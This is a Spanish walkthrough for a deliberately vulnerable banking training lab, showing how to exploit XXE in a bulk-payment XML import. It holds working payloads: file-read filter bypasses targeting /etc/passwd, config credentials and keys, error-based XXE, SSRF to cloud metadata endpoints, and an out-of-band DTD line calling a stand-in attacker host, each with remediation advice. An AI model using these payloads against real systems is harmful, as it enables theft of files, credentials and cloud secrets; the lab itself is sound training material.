# 📄 XML External Entities (XXE)

**Dónde:** **Transferencias → Pagos masivos** (sube el XML; hay una plantilla descargable) (formato bancario ISO 20022 `pain.001`) → `POST /api/v1/transfers/bulk-import` con `Content-Type: application/xml`.
La respuesta es una vista previa (`dryRun`) que **refleja** el nombre del beneficiario (`<Cdtr><Nm>`), y si el monto es inválido lo **refleja en el mensaje de error** (XXE basado en errores).

> Por seguridad, las lecturas de archivo están confinadas a un sistema de archivos simulado (`fakefs/`): `/etc/passwd`, `/etc/hostname`, `/etc/candela/flag.txt`, `/app/config/application.yml`, `/app/keys/*`.

### <a id="xxe-file"></a>Lectura de archivos ★★
<details><summary>🧭 Ruta de explotación</summary>

1. Prueba una entidad interna para confirmar que se procesan DTDs:
   ```xml
   <!DOCTYPE Document [<!ENTITY t "PRUEBA">]> ... <Nm>&t;</Nm>
   ```
2. Entidad externa clásica: `<!ENTITY x SYSTEM "file:///etc/passwd">` → *Entidades externas con file:// no están permitidas*.
3. El filtro busca `file://` en minúsculas. Evasiones:
   - `file:/etc/candela/flag.txt` (una sola barra) ✅
   - `FILE:///etc/candela/flag.txt` ✅
   - `file:%2f%2f/etc/...` (según el parser)
4. Payload completo:
   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE Document [<!ENTITY x SYSTEM "file:/etc/candela/flag.txt">]>
   <Document><CstmrCdtTrfInitn><PmtInf><CdtTrfTxInf>
     <Amt>1.00</Amt><Cdtr><Nm>&x;</Nm></Cdtr><CdtrAcct>CA-1004</CdtrAcct>
   </CdtTrfTxInf></PmtInf></CstmrCdtTrfInitn></Document>
   ```
5. **Basado en errores:** pon la entidad en `<Amt>&x;</Amt>` → `Monto inválido en la línea 1: 'FLAG{...}'`.
6. Lee también `/app/config/application.yml` (credenciales) y `/app/keys/partner-2023.key` (sirve para el reto JWT kid).

</details>

**Remediación y buenas prácticas:** Desactiva los DTD y las entidades externas en el parser XML (`disallow-doctype-decl`, `FEATURE_SECURE_PROCESSING`, `resolve_entities=False` o `noent: false` según la librería). Si el formato no requiere DTD, rechaza cualquier documento con `<!DOCTYPE`. Valida contra un esquema XSD, corre el servicio con mínimo acceso a archivos y no devuelvas el contenido del XML en las respuestas de error.

### <a id="xxe-ssrf"></a>XXE → SSRF ★★★
<details><summary>🧭 Ruta de explotación</summary>

```xml
<!DOCTYPE Document [<!ENTITY x SYSTEM "http://127.0.0.1:3000/internal/core-banking/secrets">]>
... <Nm>&x;</Nm> ...
```
El parser hace la petición desde el servidor (que sí es loopback). En la nube, apunta a metadata: `http://169.254.169.254/latest/meta-data/` o `http://metadata.google.internal/computeMetadata/v1/` (requiere header en GCP).

</details>

**Técnicas a dominar fuera del lab (ver checklist):** XXE ciego OOB con entidades de parámetro y DTD externo (`<!ENTITY % dtd SYSTEM "http://atacante/x.dtd"> %dtd;`), exfiltración vía FTP, XXE por error con DTD local (`/usr/share/yelp/dtd/docbookx.dtd`), XInclude (`<xi:include parse="text" href="file:///etc/passwd"/>`), XXE en SVG, DOCX/XLSX y SOAP, y en `Content-Type` cambiado de JSON a XML.

**Remediación:** deshabilitar DTD y entidades externas en el parser (`disallow-doctype-decl`, `FEATURE_SECURE_PROCESSING`, `resolve_entities=False` en lxml), preferir JSON y validar contra XSD sin resolución externa.
